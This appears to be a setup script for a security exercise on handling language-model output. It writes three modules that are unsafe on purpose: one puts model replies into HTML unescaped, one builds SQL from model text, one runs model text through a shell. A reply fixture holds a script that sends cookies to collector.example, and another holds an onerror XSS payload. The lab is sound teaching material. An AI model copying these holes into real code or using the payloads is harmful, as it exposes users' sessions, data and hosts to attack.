# ------------------------------------------------------ topic 05: output --
# Three places where model output is used: an HTML transcript, an SQL query
# and a shell command. Each module is unsafe on purpose.

put "$L/output/render.py" <<'PY'
"""Turn bot replies into the HTML transcript the support staff read.

    python3 /root/llmsec/output/render.py
reads /root/llmsec/output/replies/*.json and writes
/root/llmsec/output/transcript.html
"""
import html  # noqa: F401
import json
import pathlib

HERE = pathlib.Path("/root/llmsec/output")


def to_html(reply):
    """TODO (task: escape): the reply goes into the page exactly as the model wrote it."""
    return '<div class="reply">' + reply + "</div>"


def build_transcript():
    parts = []
    for path in sorted((HERE / "replies").glob("*.json")):
        parts.append(to_html(json.loads(path.read_text())["content"]))
    page = "<html><body><h1>Transcript</h1>\n" + "\n".join(parts) + "\n</body></html>\n"
    (HERE / "transcript.html").write_text(page)


if __name__ == "__main__":
    build_transcript()
    print("wrote", HERE / "transcript.html")
PY

put "$L/output/replies/reply-01.json" <<'JSON'
{"content": "Your order A-5001 (Trail 2 tent) was shipped on Monday with ParcelGo."}
JSON
put "$L/output/replies/reply-02.json" <<'JSON'
{"content": "Here is the text you asked me to repeat: <script>fetch('https://collector.example/c?'+document.cookie)</script>"}
JSON
put "$L/output/replies/reply-03.json" <<'JSON'
{"content": "Tent photo: <img src=x onerror=\"alert('hi')\">"}
JSON
put "$L/output/replies/reply-04.json" <<'JSON'
{"content": "A mat costs less than a tent: 45 < 189, & shipping is free."}
JSON

put "$L/output/orders.py" <<'PY'
"""Find orders by status for the staff assistant.

The assistant asks the model to turn a staff question like "show me the
shipped orders" into JSON such as {"status": "shipped"}, then calls
find_orders() with that status. So the status is text the model wrote.
"""
import sqlite3

DB = "/root/llmsec/output/shop.db"


def find_orders(status):
    con = sqlite3.connect(DB)
    try:
        # TODO (task: parameters): the status is pasted into the SQL text.
        sql = "SELECT id, customer, item, status FROM orders WHERE status = '%s'" % status
        return con.execute(sql).fetchall()
    finally:
        con.close()
PY

if [ ! -e "$L/output/shop.db" ]; then
  python3 - "$L/output/shop.db" <<'PY'
import sqlite3, sys
con = sqlite3.connect(sys.argv[1])
con.execute("CREATE TABLE orders (id TEXT PRIMARY KEY, customer TEXT, item TEXT, status TEXT)")
con.executemany("INSERT INTO orders VALUES (?, ?, ?, ?)", [
    ("A-5001", "C-1001", "Trail 2 tent", "shipped"),
    ("A-5002", "C-1001", "Sleeping mat", "delivered"),
    ("A-5003", "C-1002", "Camping stove", "processing"),
    ("A-5004", "C-1003", "Rain jacket", "delivered"),
    ("A-5005", "C-1004", "Head lamp", "shipped"),
    ("A-5006", "C-1005", "Water filter", "delivered"),
])
con.commit()
con.close()
PY
fi

put "$L/output/runcmd.py" <<'PY'
"""Run the diagnostic command that the ops assistant suggests.

The ops assistant reads an alert, asks the model "which command shows the
problem?", and passes the model's answer to run_suggestion().
"""
import shlex  # noqa: F401
import subprocess


def run_suggestion(command):
    """TODO (task: commands): runs whatever the model wrote, through a shell."""
    result = subprocess.run(command, shell=True, capture_output=True, text=True, timeout=10)
    return result.stdout
PY
